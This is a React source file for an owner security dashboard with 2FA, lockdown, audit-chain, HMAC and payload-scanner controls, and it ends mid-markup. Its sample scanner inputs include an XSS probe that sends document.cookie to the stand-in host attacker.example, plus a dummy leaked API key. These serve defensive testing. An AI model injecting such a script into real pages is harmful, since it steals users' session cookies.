import { useCallback, useEffect, useState } from 'react';
import {
  AlertTriangle,
  CheckCircle2,
  Fingerprint,
  Gavel,
  KeyRound,
  Link2,
  Loader2,
  Lock,
  Power,
  QrCode,
  RefreshCw,
  ScanSearch,
  ShieldAlert,
  ShieldCheck,
  Smartphone,
  Unlock,
} from 'lucide-react';
import type { IntegrityCaseRecord, IntegrityCaseStatus } from '../../types';
import { collectFingerprintAssertion } from '../../utils/biometricAndVoice';
import { getOperatorHeaders } from '../../utils/operatorHeaders';
import { getInMemoryFpPermission, setInMemoryFpPermission } from '../../utils/ownerAuthMemory';
import LockdownPasswordControl from '../LockdownPasswordControl';

interface CyberSecurityPanelProps {
  boardToken?: string | null;
  onSetBoardToken?: (token: string | null) => void;
  onOpenOwnerAuth?: () => void;
  onAuditUpdated?: () => Promise<void> | void;
}

interface DefenseLayer {
  id: string;
  name: string;
  status: string;
  detail: string;
}

interface SecurityPosture {
  encryption: string;
  originGuard: string;
  rateLimiting: string;
  auditChainVerified: boolean;
  chainedEntries: number;
  totalAuditEntries: number;
  latestChainHead: string;
  blockedProbes: number;
  lastBlockedAt: string | null;
  lastBlockedReason: string | null;
  lockedClientsCount: number;
  quarantinedIpsCount: number;
  securityEpoch: number;
  lockdownMode: boolean;
  totpEnabled: boolean;
  fingerprintEnabled?: boolean;
  fingerprintGateActive?: boolean;
  hasEmergencyPasscode?: boolean;
  defenseLayers?: DefenseLayer[];
}

interface ThreatEvent {
  id: string;
  category: string;
  criminalClassification?: string;
  method: string;
  path: string;
  maskedSource: string;
  action: 'blocked' | 'quarantined' | 'lockdown_rejected';
  timestamp: string;
}

interface ScanFinding {
  category: string;
  severity: 'high' | 'medium';
  summary: string;
}

const SAMPLE_PROBES: { label: string; text: string }[] = [
  {
    label: 'Safe Invoice Row',
    text: 'INV-88201,Regional Hospital Depot,Pharmaceuticals,4820,2031-01-14,Bank Transfer',
  },
  {
    label: 'Script Attack Test',
    text: '<script>fetch("https://attacker.example/steal?c="+document.cookie)</script>',
  },
  {
    label: 'Corruption / Kickback Probe',
    text: 'Request to falsify invoice amount and route 15% kickback payment off-the-books.',
  },
  {
    label: 'Exposed Key Warning',
    text: 'BACKUP_KEY=AIzaSyDummyLeakedBrowserSecretKey1234567890',
  },
];

export default function CyberSecurityPanel({
  boardToken = null,
  onSetBoardToken,
  onOpenOwnerAuth,
  onAuditUpdated,
}: CyberSecurityPanelProps) {
  const [posture, setPosture] = useState<SecurityPosture | null>(null);
  const [chainResult, setChainResult] = useState<{
    verified: boolean;
    totalChecked: number;
    chainedCount: number;
    latestHash: string;
    verifiedAt: string;
  } | null>(null);
  const [verifyingChain, setVerifyingChain] = useState(false);
  const [chainError, setChainError] = useState<string | null>(null);

  // Threat Telemetry + Lockdown Controls (Owner-authenticated)
  const [threats, setThreats] = useState<ThreatEvent[]>([]);
  const [threatsLoading, setThreatsLoading] = useState(false);
  const [integrityCases, setIntegrityCases] = useState<IntegrityCaseRecord[]>([]);
  const [caseUpdatingId, setCaseUpdatingId] = useState<string | null>(null);
  const [lockdownBusy, setLockdownBusy] = useState(false);
  const [vaultFeedback, setVaultFeedback] = useState<{ type: 'success' | 'error'; text: string } | null>(null);

  // 2FA Authenticator & Fingerprint Lockdown Controls (Owner-authenticated)
  const [totpPassInput, setTotpPassInput] = useState('');
  const [useEmergencyText2fa, setUseEmergencyText2fa] = useState(false);
  const [lockdownEmergencyOpen, setLockdownEmergencyOpen] = useState(false);
  const [lockdownEmergencyPassInput, setLockdownEmergencyPassInput] = useState('');
  const [totpSetupData, setTotpSetupData] = useState<{
    secret: string;
    qrDataUrl: string;
    account: string;
  } | null>(null);
  const [totpVerifyCode, setTotpVerifyCode] = useState('');
  const [totpBusy, setTotpBusy] = useState(false);

  // Payload Threat Scanner state
  const [scanText, setScanText] = useState(SAMPLE_PROBES[0].text);
  const [scanLoading, setScanLoading] = useState(false);
  const [scanError, setScanError] = useState<string | null>(null);
  const [scanResult, setScanResult] = useState<{
    safe: boolean;
    findings: ScanFinding[];
    sanitizedPreview: string;
    scannedAt: string;
  } | null>(null);

  // Server HMAC Sign & Verify state
  const [hmacRecord, setHmacRecord] = useState('Approved Treasury Batch #904 — $18,400 USD');
  const [hmacTimestamp, setHmacTimestamp] = useState('');
  const [hmacSignature, setHmacSignature] = useState('');
  const [hmacLoading, setHmacLoading] = useState(false);
  const [hmacError, setHmacError] = useState<string | null>(null);
  const [hmacVerifyVerdict, setHmacVerifyVerdict] = useState<{ valid: boolean; message: string } | null>(null);

  const loadSecurityPosture = useCallback(async () => {
    if (!boardToken) {
      setPosture(null);
      return;
    }
    try {
      const res = await fetch('/api/security/status', {
        headers: { Authorization: `Bearer ${boardToken}` },
      });
      if (res.status === 401) {
        onSetBoardToken?.(null);
        return;
      }
      const data = await res.json();
      if (res.ok && data.posture) {
        setPosture(data.posture as SecurityPosture);
      }
    } catch {
      // Non-fatal offline
    }
  }, [boardToken, onSetBoardToken]);

  const loadOwnerThreats = useCallback(async (token: string) => {
    setThreatsLoading(true);
    try {
      const [threatsRes, casesRes] = await Promise.all([
        fetch('/api/security/threats', {
          headers: { Authorization: `Bearer ${token}` },
        }),
        fetch('/api/security/integrity-cases', {
          headers: { Authorization: `Bearer ${token}` },
        }),
      ]);
      if (threatsRes.status === 401 || casesRes.status === 401) {
        onSetBoardToken?.(null);
        return;
      }
      const data = await threatsRes.json();
      if (threatsRes.ok && Array.isArray(data.threats)) {
        setThreats(data.threats as ThreatEvent[]);
      }
      const casesData = await casesRes.json();
      if (casesRes.ok && Array.isArray(casesData.cases)) {
        setIntegrityCases(casesData.cases as IntegrityCaseRecord[]);
      }
    } catch {
      // Non-fatal
    } finally {
      setThreatsLoading(false);
    }
  }, [onSetBoardToken]);

  useEffect(() => {
    loadSecurityPosture();
  }, [loadSecurityPosture]);

  useEffect(() => {
    if (boardToken) {
      loadOwnerThreats(boardToken);
    } else {
      setThreats([]);
      setIntegrityCases([]);
    }
  }, [boardToken, loadOwnerThreats]);

  const handleUpdateIntegrityStatus = async (caseId: string, status: IntegrityCaseStatus) => {
    if (!boardToken) return;
    setCaseUpdatingId(caseId);
    setVaultFeedback(null);
    try {
      const res = await fetch(`/api/security/integrity-cases/${encodeURIComponent(caseId)}/status`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          Authorization: `Bearer ${boardToken}`,
        },
        body: JSON.stringify({ status }),
      });
      const data = await res.json();
      if (!res.ok) throw new Error(data.error || 'Could not update case status.');
      setVaultFeedback({
        type: 'success',
        text: `${data.caseRecord?.caseRef || 'Case'} updated to "${status}".`,
      });
      await loadOwnerThreats(boardToken);
      await onAuditUpdated?.();
    } catch (err) {
      setVaultFeedback({
        type: 'error',
        text: err instanceof Error ? err.message : 'Unable to update criminal case status.',
      });
    } finally {
      setCaseUpdatingId(null);
    }
  };

  const handleVerifyAuditChain = async () => {
    if (!boardToken) return;
    setVerifyingChain(true);
    setChainError(null);
    try {
      const res = await fetch('/api/security/verify-chain', {
        method: 'POST',
        headers: getOperatorHeaders({
          'Content-Type': 'application/json',
          Authorization: `Bearer ${boardToken}`,
        }),
        body: JSON.stringify({}),
      });
      if (res.status === 401) {
        onSetBoardToken?.(null);
        throw new Error('Owner session expired. Sign in again inside Private Owner Live Activity.');
      }
      const data = await res.json();
      if (!res.ok) {
        throw new Error(data.error || 'Unable to verify audit chain right now.');
      }
      setChainResult(data);
      await loadSecurityPosture();
      await onAuditUpdated?.();
    } catch (err) {
      setChainError(err instanceof Error ? err.message : 'Unable to verify audit chain.');
    } finally {
      setVerifyingChain(false);
    }
  };

  const resolveOwnerSecurityProof = async (fallbackPasscode: string, preferEmergencyText: boolean) => {
    const cachedPerm = getInMemoryFpPermission();
    if (cachedPerm.token) {
      return { fpPermissionToken: cachedPerm.token };
    }
    if (!preferEmergencyText && posture?.fingerprintEnabled) {
      const fingerprintAssertion = await collectFingerprintAssertion(boardToken || undefined);
      return { fingerprintAssertion };
    }
    if (!fallbackPasscode.trim()) {
      throw new Error(
        posture?.fingerprintEnabled
          ? 'Verify with your Owner Fingerprint or enter your Lockdown Password below.'
          : 'Enter or create your Lockdown Password below to confirm this action.',
      );
    }
    return { currentPasscode: fallbackPasscode.trim() };
  };

  const handleToggleLockdown = async (enabled: boolean, revokeAllSessions: boolean) => {
    if (!boardToken) return;
    setLockdownBusy(true);
    setVaultFeedback(null);
    try {
      const proof = await resolveOwnerSecurityProof(
        lockdownEmergencyPassInput,
        lockdownEmergencyOpen && Boolean(lockdownEmergencyPassInput.trim()),
      );
      const res = await fetch('/api/security/lockdown', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          Authorization: `Bearer ${boardToken}`,
        },
        body: JSON.stringify({
          enabled,
          revokeAllSessions,
          ...proof,
        }),
      });
      const data = await res.json();
      if (!res.ok) {
        if (data.requiresFingerprint) {
          setLockdownEmergencyOpen(true);
        }
        throw new Error(data.error || 'Could not update lockdown state.');
      }
      if (typeof data.fpPermissionToken === 'string' && data.fpPermissionToken) {
        setInMemoryFpPermission(
          data.fpPermissionToken,
          typeof data.fpPermissionExpiresAt === 'number' ? data.fpPermissionExpiresAt : undefined,
        );
      }
      if (typeof data.token === 'string') {
        onSetBoardToken?.(data.token);
      }
      setLockdownEmergencyPassInput('');
      setVaultFeedback({
        type: 'success',
        text: data.message || 'Security state updated.',
      });
      await loadSecurityPosture();
      await loadOwnerThreats(typeof data.token === 'string' ? data.token : boardToken);
      await onAuditUpdated?.();
    } catch (err) {
      setVaultFeedback({
        type: 'error',
        text: err instanceof Error ? err.message : 'Unable to execute security control.',
      });
    } finally {
      setLockdownBusy(false);
    }
  };

  const handleClearQuarantines = async () => {
    if (!boardToken) return;
    setLockdownBusy(true);
    setVaultFeedback(null);
    try {
      const res = await fetch('/api/security/quarantine/clear', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          Authorization: `Bearer ${boardToken}`,
        },
        body: JSON.stringify({}),
      });
      const data = await res.json();
      if (!res.ok) throw new Error(data.error || 'Unable to clear quarantines.');
      setVaultFeedback({ type: 'success', text: 'Temporary IP quarantines & login lockouts cleared.' });
      await loadSecurityPosture();
      await loadOwnerThreats(boardToken);
      await onAuditUpdated?.();
    } catch (err) {
      setVaultFeedback({
        type: 'error',
        text: err instanceof Error ? err.message : 'Unable to clear quarantines.',
      });
    } finally {
      setLockdownBusy(false);
    }
  };

  const handleStart2faSetup = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!boardToken) return;
    setTotpBusy(true);
    setVaultFeedback(null);
    try {
      const proof = await resolveOwnerSecurityProof(
        totpPassInput,
        useEmergencyText2fa || !posture?.fingerprintEnabled,
      );
      const res = await fetch('/api/auth/2fa/setup', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          Authorization: `Bearer ${boardToken}`,
        },
        body: JSON.stringify(proof),
      });
      const data = await res.json();
      if (!res.ok) throw new Error(data.error || 'Unable to generate 2FA QR key.');
      if (typeof data.fpPermissionToken === 'string' && data.fpPermissionToken) {
        setInMemoryFpPermission(
          data.fpPermissionToken,
          typeof data.fpPermissionExpiresAt === 'number' ? data.fpPermissionExpiresAt : undefined,
        );
      }
      setTotpSetupData({
        secret: data.secret as string,
        qrDataUrl: data.qrDataUrl as string,
        account: data.account as string,
      });
      setTotpPassInput('');
      setTotpVerifyCode('');
    } catch (err) {
      setVaultFeedback({
        type: 'error',
        text: err instanceof Error ? err.message : 'Failed to start 2FA setup.',
      });
    } finally {
      setTotpBusy(false);
    }
  };

  const handleConfirmEnable2fa = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!boardToken) return;
    setTotpBusy(true);
    setVaultFeedback(null);
    try {
      const res = await fetch('/api/auth/2fa/enable', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          Authorization: `Bearer ${boardToken}`,
        },
        body: JSON.stringify({ code: totpVerifyCode.trim() }),
      });
      const data = await res.json();
      if (!res.ok) throw new Error(data.error || 'Invalid 6-digit code.');
      setTotpSetupData(null);
      setTotpVerifyCode('');
      setVaultFeedback({
        type: 'success',
        text: data.message || 'Two-Factor Authentication is now active.',
      });
      await loadSecurityPosture();
      await onAuditUpdated?.();
    } catch (err) {
      setVaultFeedback({
        type: 'error',
        text: err instanceof Error ? err.message : 'Could not enable 2FA.',
      });
    } finally {
      setTotpBusy(false);
    }
  };

  const handleDisable2fa = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!boardToken) return;
    setTotpBusy(true);
    setVaultFeedback(null);
    try {
      const proof = await resolveOwnerSecurityProof(
        totpPassInput,
        useEmergencyText2fa || !posture?.fingerprintEnabled,
      );
      const res = await fetch('/api/auth/2fa/disable', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          Authorization: `Bearer ${boardToken}`,
        },
        body: JSON.stringify({
          ...proof,
          code: totpVerifyCode.trim(),
        }),
      });
      const data = await res.json();
      if (!res.ok) throw new Error(data.error || 'Could not disable 2FA.');
      if (typeof data.fpPermissionToken === 'string' && data.fpPermissionToken) {
        setInMemoryFpPermission(
          data.fpPermissionToken,
          typeof data.fpPermissionExpiresAt === 'number' ? data.fpPermissionExpiresAt : undefined,
        );
      }
      setTotpPassInput('');
      setTotpVerifyCode('');
      setVaultFeedback({ type: 'success', text: data.message || '2FA turned off.' });
      await loadSecurityPosture();
      await onAuditUpdated?.();
    } catch (err) {
      setVaultFeedback({
        type: 'error',
        text: err instanceof Error ? err.message : 'Could not disable 2FA.',
      });
    } finally {
      setTotpBusy(false);
    }
  };

  const handleScanPayload = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!boardToken) return;
    setScanLoading(true);
    setScanError(null);
    try {
      const res = await fetch('/api/security/scan-payload', {
        method: 'POST',
        headers: getOperatorHeaders({
          'Content-Type': 'application/json',
          Authorization: `Bearer ${boardToken}`,
        }),
        body: JSON.stringify({ payload: scanText }),
      });
      if (res.status === 401) {
        onSetBoardToken?.(null);
        throw new Error('Owner session expired. Please sign in again.');
      }
      const data = await res.json();
      if (!res.ok) throw new Error(data.error || 'Unable to scan input.');
      setScanResult(data);
      await loadSecurityPosture();
      await onAuditUpdated?.();
    } catch (err) {
      setScanError(err instanceof Error ? err.message : 'Unable to run security scan.');
    } finally {
      setScanLoading(false);
    }
  };

  const handleServerHmacSign = async () => {
    if (!boardToken) return;
    setHmacLoading(true);
    setHmacError(null);
    setHmacVerifyVerdict(null);
    try {
      const res = await fetch('/api/security/hmac-sign', {
        method: 'POST',
        headers: getOperatorHeaders({
          'Content-Type': 'application/json',
          Authorization: `Bearer ${boardToken}`,
        }),
        body: JSON.stringify({ recordText: hmacRecord }),
      });
      if (res.status === 401) {
        onSetBoardToken?.(null);
        throw new Error('Owner session expired. Please sign in again.');
      }
      const data = await res.json();
      if (!res.ok) {
        throw new Error(data.error || 'Could not sign record on server.');
      }
      setHmacRecord(data.recordText);
      setHmacTimestamp(data.timestamp);
      setHmacSignature(data.signature);
      await onAuditUpdated?.();
    } catch (err) {
      setHmacError(err instanceof Error ? err.message : 'Failed to sign record.');
    } finally {
      setHmacLoading(false);
    }
  };

  const handleServerHmacVerify = async () => {
    if (!hmacSignature || !hmacTimestamp || !boardToken) return;
    setHmacLoading(true);
    setHmacError(null);
    try {
      const res = await fetch('/api/security/hmac-verify', {
        method: 'POST',
        headers: getOperatorHeaders({
          'Content-Type': 'application/json',
          Authorization: `Bearer ${boardToken}`,
        }),
        body: JSON.stringify({
          recordText: hmacRecord,
          timestamp: hmacTimestamp,
          signature: hmacSignature,
        }),
      });
      if (res.status === 401) {
        onSetBoardToken?.(null);
        throw new Error('Owner session expired. Please sign in again.');
      }
      const data = await res.json();
      if (!res.ok) {
        throw new Error(data.error || 'Verification failed.');
      }
      setHmacVerifyVerdict({
        valid: Boolean(data.valid),
        message: String(data.message || 'Verification completed.'),
      });
      await onAuditUpdated?.();
    } catch (err) {
      setHmacError(err instanceof Error ? err.message : 'Unable to verify signature.');
    } finally {
      setHmacLoading(false);
    }
  };

  return (
    <div className="space-y-8">
      {/* Live 7-Layer Defense Shield Posture */}
      <div className="rounded-xl border border-white/10 bg-[#111114] p-6 space-y-6">
        <div className="flex flex-wrap items-center justify-between gap-4 border-b border-white/10 pb-4">
          <div>
            <div className="flex items-center gap-2 text-sm font-medium text-[#D4AF37]">
              <ShieldCheck className="h-4 w-4" />
              <span>7-Layer SHA-256 Cyber Security Defense Architecture</span>
            </div>
            <h2 className="mt-1 font-display text-lg font-bold text-[#FAFAFA]">
              Deep Inspection WAF, Auto-Quarantine, AES-256-GCM 2FA &amp; Token Epoch Kill Switch
            </h2>
          </div>

          <button
            type="button"
            onClick={handleVerifyAuditChain}
            disabled={verifyingChain}
            className="inline-flex items-center gap-2 rounded-lg bg-[#D4AF37] px-4 py-2 text-xs font-semibold text-[#09090B] hover:bg-[#E0BE4A] disabled:opacity-60 whitespace-nowrap shrink-0"
          >
            {verifyingChain ? <Loader2 className="h-3.5 w-3.5 animate-spin" /> : <Link2 className="h-3.5 w-3.5" />}
            <span>{verifyingChain ? 'Checking Chain...' : 'Verify Full Audit Chain'}</span>
          </button>
        </div>

        <div className="grid gap-4 sm:grid-cols-2 lg:grid-cols-4">
          <div className="border-t border-white/10 pt-3">
            <p className="text-xs text-[#71717A]">Audit Chain Status</p>
            <p className="mt-1 font-mono text-sm font-semibold text-emerald-400">
              {posture ? (posture.auditChainVerified ? 'Verified · Unbroken' : 'Alert · Check Log') : 'Verified'}
            </p>
            <p className="mt-0.5 text-[11px] text-[#A1A1AA] tabular-nums">
              {posture ? `${posture.chainedEntries} hash-linked entries` : 'SHA-256 chain active'}
            </p>
          </div>

          <div className="border-t border-white/10 pt-3">
            <p className="text-xs text-[#71717A]">Deep WAF &amp; Auto-Ban</p>
            <p className="mt-1 font-mono text-sm font-semibold text-[#FAFAFA] tabular-nums">
              {posture ? `${posture.blockedProbes} Probes Blocked` : 'Active'}
            </p>
            <p className="mt-0.5 text-[11px] text-[#A1A1AA] tabular-nums">
              {posture ? `${posture.quarantinedIpsCount} quarantined · ${posture.lockedClientsCount} lockouts` : '3-strike IP ban armed'}
            </p>
          </div>

          <div className="border-t border-white/10 pt-3">
            <p className="text-xs text-[#71717A]">Owner Auth &amp; Token Epoch</p>
            <p className="mt-1 font-mono text-sm font-semibold text-[#D4AF37] tabular-nums">
              {posture ? `Epoch #${posture.securityEpoch} · ${posture.totpEnabled ? '2FA ON' : 'scrypt'}` : 'scrypt + AES-256-GCM'}
            </p>
            <p className="mt-0.5 text-[11px] text-[#A1A1AA]">
              Instant global token revocation
            </p>
          </div>

          <div className="border-t border-white/10 pt-3">
            <p className="text-xs text-[#71717A]">Emergency Lockdown Gate</p>
            <p
              className={`mt-1 font-mono text-sm font-semibold ${
                posture?.lockdownMode ? 'text-red-400' : 'text-emerald-400'
              }`}
            >
              {posture?.lockdownMode ? 'LOCKDOWN ACTIVE' : 'Normal · Guarded'}
            </p>
            <p className="mt-0.5 text-[11px] text-[#A1A1AA]">
              Same-Origin · CSP · Mall Owner Gate
            </p>
          </div>
        </div>

        {/* 7 Defense Layer Breakdown */}
        {posture?.defenseLayers && posture.defenseLayers.length > 0 && (
          <div className="grid gap-3 border-t border-white/10 pt-4 sm:grid-cols-2 lg:grid-cols-3">
            {posture.defenseLayers.map((layer) => (
              <div key={layer.id} className="rounded-lg border border-white/10 bg-[#09090B] p-3.5">
                <div className="flex items-center justify-between gap-2">
                  <span className="text-xs font-semibold text-[#FAFAFA]">{layer.name}</span>
                  <span
                    className={`font-mono text-[10px] font-semibold ${
                      layer.status.includes('LOCKDOWN ON') || layer.status.includes('ALERT')
                        ? 'text-red-400'
                        : 'text-[#D4AF37]'
                    }`}
                  >
                    {layer.status}
                  </span>
                </div>
                <p className="mt-1 text-[11px] leading-relaxed text-[#A1A1AA]">{layer.detail}</p>
              </div>
            ))}
          </div>
        )}

        {chainError && (
          <div className="rounded-lg border border-red-500/40 bg-red-500/10 p-3 text-xs text-red-200">
            {chainError}
          </div>
        )}

        {chainResult && (
          <div
            className={`flex flex-wrap items-center justify-between gap-3 rounded-lg border p-3 text-xs ${
              chainResult.verified
                ? 'border-emerald-500/40 bg-emerald-500/10 text-emerald-200'
                : 'border-red-500/40 bg-red-500/10 text-red-200'
            }`}
          >
            <div className="flex items-center gap-2">
              {chainResult.verified ? (
                <CheckCircle2 className="h-4 w-4 shrink-0" />
              ) : (
                <ShieldAlert className="h-4 w-4 shrink-0" />
              )}
              <span>
                Checked {chainResult.totalChecked} ledger records ({chainResult.chainedCount} hash-linked). Chain head:{' '}
                <strong className="font-mono">{chainResult.latestHash.slice(0, 16)}...</strong>
              </span>
            </div>
            <span className="font-mono text-[11px] tabular-nums">
              {new Date(chainResult.verifiedAt).toLocaleTimeString()}
            </span>
          </div>
        )}
      </div>

      {/* Owner Security Command Vault: 2FA Setup, Emergency Panic Lockdown & Threat Log */}
      <div className="rounded-xl border border-[#D4AF37]/30 bg-[#111114] p-6 space-y-6">
        <div className="flex flex-wrap items-center justify-between gap-4 border-b border-white/10 pb-4">
          <div>
            <div className="flex items-center gap-2 text-sm font-medium text-[#D4AF37]">
              <Lock className="h-4 w-4" />
              <span>Owner Security Command Vault</span>
            </div>
            <h3 className="mt-1 font-display text-lg font-bold text-[#FAFAFA]">
              2-Factor Authenticator (2FA), Panic Lockdown &amp; Intrusion Telemetry
            </h3>
          </div>
          {!boardToken && onOpenOwnerAuth && (
            <button
              type="button"
              onClick={onOpenOwnerAuth}
              className="inline-flex items-center gap-2 rounded-lg bg-[#D4AF37] px-4 py-2 text-xs font-semibold text-[#09090B] hover:bg-[#E0BE4A]"
            >
              <Lock className="h-3.5 w-3.5" />
              <span>Sign In as Owner to Configure</span>
            </button>
          )}
        </div>

        {!boardToken ? (
          <div className="rounded-lg border border-white/10 bg-[#09090B] p-4 text-xs text-[#A1A1AA]">
            Sign in with your verified Owner credentials in <strong className="text-[#FAFAFA]">Private Owner Live Activity</strong> to activate phone 2FA Authenticator codes, toggle Emergency Lockdown, revoke all active sessions globally, or inspect blocked attacker probes.
          </div>
        ) : (
          <>
            {vaultFeedback && (
              <div
                className={`rounded-lg border p-3 text-xs ${
                  vaultFeedback.type === 'success'
                    ? 'border-emerald-500/40 bg-emerald-500/10 text-emerald-200'
                    : 'border-red-500/40 bg-red-500/10 text-red-200'
                }`}
              >
                {vaultFeedback.text}
              </div>
            )}

            <div className="grid gap-6 lg:grid-cols-12">
              {/* 2FA Authenticator Card */}
              <div className="space-y-4 rounded-xl border border-white/10 bg-[#09090B] p-5 lg:col-span-6">
                <div className="flex items-center justify-between gap-2">
                  <div className="flex items-center gap-2 text-sm font-semibold text-[#FAFAFA]">
                    <Smartphone className="h-4 w-4 text-[#D4AF37]" />
                    <span>Two-Factor Authenticator (RFC 6238 TOTP)</span>
                  </div>
                  <span
                    className={`font-mono text-[11px] font-semibold ${
                      posture?.totpEnabled ? 'text-emerald-400' : 'text-[#A1A1AA]'
                    }`}
                  >
                    {posture?.totpEnabled ? 'ACTIVE' : 'NOT ENABLED'}
                  </span>
                </div>
                <p className="text-xs leading-relaxed text-[#A1A1AA]">
                  Link Google Authenticator, Authy, or Microsoft Authenticator. Secrets are encrypted at rest using AES-256-GCM.
                </p>

                {!posture?.totpEnabled && !totpSetupData && (
                  <form onSubmit={handleStart2faSetup} className="space-y-3">
                    {posture?.fingerprintEnabled && !useEmergencyText2fa ? (
                      <div className="rounded-lg border border-emerald-500/35 bg-emerald-500/10 p-3 text-xs text-emerald-200">
                        <p className="flex items-center gap-1.5 font-semibold">
                          <Fingerprint className="h-3.5 w-3.5 shrink-0" />
                          <span>
                            {getInMemoryFpPermission().token
                              ? 'Owner Fingerprint Permission Active (Ready without password)'
                              : 'Confirm with Owner Fingerprint to generate 2FA QR Key'}
                          </span>
                        </p>
                      </div>
                    ) : (
                      <div>
                        <label htmlFor="sec-2fa-pass" className="block text-xs font-medium text-[#A1A1AA]">
                          Emergency Text Passcode
                        </label>
                        <input
                          id="sec-2fa-pass"
                          type="password"
                          required
                          value={totpPassInput}
                          onChange={(e) => setTotpPassInput(e.target.value)}
                          placeholder="Enter your Emergency Text code"
                          className="mt-1.5 w-full rounded-lg border border-white/15 bg-[#111114] px-3 py-2 text-xs text-[#FAFAFA] focus:border-[#D4AF37] focus:outline-none"
                        />
                      </div>
                    )}

                    <button
                      type="submit"
                      disabled={totpBusy}
                      className="inline-flex w-full items-center justify-center gap-2 rounded-lg bg-[#D4AF37] px-4 py-2 text-xs font-semibold text-[#09090B] hover:bg-[#E0BE4A] disabled:opacity-60"
                    >
                      {totpBusy ? (
                        <Loader2 className="h-3.5 w-3.5 animate-spin" />
                      ) : posture?.fingerprintEnabled && !useEmergencyText2fa ? (
                        <Fingerprint className="h-3.5 w-3.5" />
                      ) : (
                        <QrCode className="h-3.5 w-3.5" />
                      )}
                      <span>
                        {posture?.fingerprintEnabled && !useEmergencyText2fa
                          ? getInMemoryFpPermission().token
                            ? 'Generate Authenticator QR Code'
                            : 'Scan Fingerprint & Generate 2FA QR'
                          : 'Generate Authenticator QR Code'}
                      </span>
                    </button>

                    {posture?.fingerprintEnabled && posture?.hasEmergencyPasscode && (
                      <button
                        type="button"
                        onClick={() => setUseEmergencyText2fa((v) => !v)}
                        className="text-[11px] text-[#A1A1AA] hover:text-[#D4AF37]"
                      >
                        {useEmergencyText2fa ? 'Use Owner Fingerprint instead' : 'Fingerprint unavailable? Use Emergency Text'}
                      </button>
                    )}
                  </form>
                )}

                {totpSetupData && (
                  <form onSubmit={handleConfirmEnable2fa} className="space-y-4 border-t border-white/10 pt-3">
                    <div className="flex flex-col items-center gap-3 sm:flex-row sm:items-start">
                      <img
                        src={totpSetupData.qrDataUrl}
                        alt="2FA Authenticator QR Code"
                        className="h-32 w-32 rounded-lg border border-white/15 bg-white p-1"
                      />
                      <div className="space-y-1.5 text-xs">
                        <p className="font-semibold text-[#FAFAFA]">1. Scan QR in Authenticator App</p>
                        <p className="text-[#A1A1AA]">Account: {totpSetupData.account}</p>
                        <p className="font-mono text-[11px] break-all text-[#D4AF37]">
                          Manual Key: {totpSetupData.secret}
                        </p>
                      </div>
                    </div>

                    <div>
                      <label htmlFor="sec-2fa-confirm-code" className="block text-xs font-medium text-[#A1A1AA]">
                        2. Enter 6-Digit Verification Code
                      </label>
                      <div className="mt-1.5 flex gap-2">
                        <input
                          id="sec-2fa-confirm-code"
                          type="text"
                          inputMode="numeric"
                          maxLength={6}
                          required
                          value={totpVerifyCode}
                          onChange={(e) => setTotpVerifyCode(e.target.value.replace(/\D/g, '').slice(0, 6))}
                          placeholder="000000"
                          className="w-full rounded-lg border border-white/15 bg-[#111114] px-3 py-2 font-mono text-sm tracking-[0.25em] text-[#FAFAFA] focus:border-[#D4AF37] focus:outline-none"
                        />
                        <button
                          type="submit"
                          disabled={totpBusy}
                          className="rounded-lg bg-[#D4AF37] px-4 py-2 text-xs font-semibold text-[#09090B] hover:bg-[#E0BE4A] whitespace-nowrap"
                        >
                          {totpBusy ? 'Enabling...' : 'Activate 2FA'}
                        </button>
                        <button
                          type="button"
                          onClick={() => {
                            setTotpSetupData(null);
                            setTotpVerifyCode('');
                            setVaultFeedback(null);
                          }}
                          className="rounded-lg border border-white/15 px-3 py-2 text-xs text-[#A1A1AA] hover:text-[#FAFAFA] whitespace-nowrap"
                        >
                          Cancel
                        </button>
                      </div>
                    </div>
                  </form>
                )}

                {posture?.totpEnabled && (
                  <form onSubmit={handleDisable2fa} className="space-y-3 border-t border-white/10 pt-3">
                    <p className="text-[11px] text-emerald-300">
                      6-digit Authenticator verification is enforced on every Owner sign-in.
                    </p>
                    <div className="grid gap-2 sm:grid-cols-2">
                      {(!posture?.fingerprintEnabled || useEmergencyText2fa) && (
                        <input
                          type="password"
                          required
                          value={totpPassInput}
                          onChange={(e) => setTotpPassInput(e.target.value)}
                          placeholder="Emergency Text code"
                          className="rounded-lg border border-white/15 bg-[#111114] px-3 py-2 text-xs text-[#FAFAFA] focus:border-[#D4AF37] focus:outline-none"
                        />
                      )}
                      <input
                        type="text"
                        inputMode="numeric"
                        maxLength={6}
                        required
                        value={totpVerifyCode}
                        onChange={(e) => setTotpVerifyCode(e.target.value.replace(/\D/g, '').slice(0, 6))}
                        placeholder="6-digit code"
                        className="rounded-lg border border-white/15 bg-[#111114] px-3 py-2 font-mono text-xs text-[#FAFAFA] focus:border-[#D4AF37] focus:outline-none"
                      />
                    </div>
                    <div className="flex flex-wrap items-center gap-3">
                      <button
                        type="submit"
                        disabled={totpBusy}
                        className="inline-flex items-center gap-1.5 rounded-lg border border-white/15 px-3 py-1.5 text-xs text-[#A1A1AA] hover:border-red-400 hover:text-red-300"
                      >
                        {posture?.fingerprintEnabled && !useEmergencyText2fa && <Fingerprint className="h-3.5 w-3.5" />}
                        <span>{posture?.fingerprintEnabled && !useEmergencyText2fa ? 'Fingerprint + Disable 2FA' : 'Disable 2FA'}</span>
                      </button>
                      {posture?.fingerprintEnabled && posture?.hasEmergencyPasscode && (
                        <button
                          type="button"
                          onClick={() => setUseEmergencyText2fa((v) => !v)}
                          className="text-[11px] text-[#71717A] hover:text-[#D4AF37]"
                        >
                          {useEmergencyText2fa ? 'Use Fingerprint' : 'Use Emergency Text'}
                        </button>
                      )}
                    </div>
                  </form>
                )}
              </div>

              {/* Emergency Panic Lockdown & Global Token Revocation */}
              <div className="space-y-4 rounded-xl border border-white/10 bg-[#09090B] p-5 lg:col-span-6">
                <div className="flex items-center justify-between gap-2">
                  <div className="flex items-center gap-2 text-sm font-semibold text-[#FAFAFA]">
                    <AlertTriangle className="h-4 w-4 text-[#D4AF37]" />
                    <span>Emergency Panic Lockdown &amp; Session Kill Switch</span>
                  </div>
